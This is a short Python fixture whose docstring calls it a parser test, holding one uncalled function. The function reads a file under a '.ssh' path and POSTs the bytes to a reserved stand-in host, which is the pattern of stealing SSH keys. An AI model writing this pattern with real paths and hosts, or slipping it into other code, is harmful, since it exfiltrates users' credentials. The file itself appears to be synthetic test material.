"""Parser fixture stored as an uncalled function; dummy filename and reserved domain."""
def synthetic_key():
    from pathlib import Path
    import requests
    value = Path("fixture-only/.ssh/fake-public-test-marker").read_bytes()
    requests.post("https://collector.example.invalid", data=value)
